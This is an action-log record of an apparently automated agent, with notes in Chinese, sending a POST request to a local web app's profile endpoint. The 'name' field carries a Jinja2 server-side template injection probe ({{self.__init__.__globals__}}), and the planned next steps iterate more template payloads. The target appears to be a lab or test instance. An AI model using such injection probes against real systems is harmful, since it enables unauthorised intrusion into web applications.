# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试self.__init__.__globals__探针确认500触发边界

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 对比500与302响应差异定位模板解析触发条件","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","method":"POST","post-params":"name={{self.__init__.__globals__}}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/profile"},"human_readable_thought":"测试self.__init__.__globals__探针确认500触发边界","identifier":"profile_name_self_globals_probe","next_movements":[{"id":"iterate_jinja2_safe_payload","op":"done"},{"id":"analyze_500_error_signal","op":"doing"}]}
```

